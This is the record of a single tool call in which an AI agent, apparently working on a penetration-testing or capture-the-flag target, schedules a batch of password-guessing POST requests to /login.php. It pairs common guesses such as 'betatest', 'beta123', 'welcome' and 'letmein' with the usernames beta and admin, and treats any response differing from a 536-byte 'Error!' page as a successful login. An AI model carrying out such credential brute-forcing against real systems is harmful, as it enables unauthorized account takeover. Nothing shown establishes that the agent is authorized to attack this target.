# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 批量提交 beta 主题词表口令对 /login.php，与 536B Error! 基线判定

## Params

```json
{"@action":"tool_compose","human_readable_thought":"批量提交 beta 主题词表口令对 /login.php，与 536B Error! 基线判定","identifier":"beta_bruteforce_batch","next_movements":[{"content":"对 /login.php 批量提交 beta 主题词表口令(betatest/beta123/welcome/letmein 等 × beta/admin)，以536B Error!基线判定","id":"beta_theme_bruteforce","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"pw_beta1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=betatest，与536字节Error!基线对比，非Error即登录成功，命中Error记录否定\",\"depends_on\":[]},{\"call_id\":\"pw_beta2\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=beta123，与536字节Error!基线对比\",\"depends_on\":[]},{\"call_id\":\"pw_beta3\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=welcome，与536字节Error!基线对比\",\"depends_on\":[]},{\"call_id\":\"pw_beta4\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=beta\u0026password=letmein，与536字节Error!基线对比\",\"depends_on\":[]},{\"call_id\":\"pw_admin1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /login.php username=admin\u0026password=betatest，与536字节Error!基线对比\",\"depends_on\":[]}]"}
```

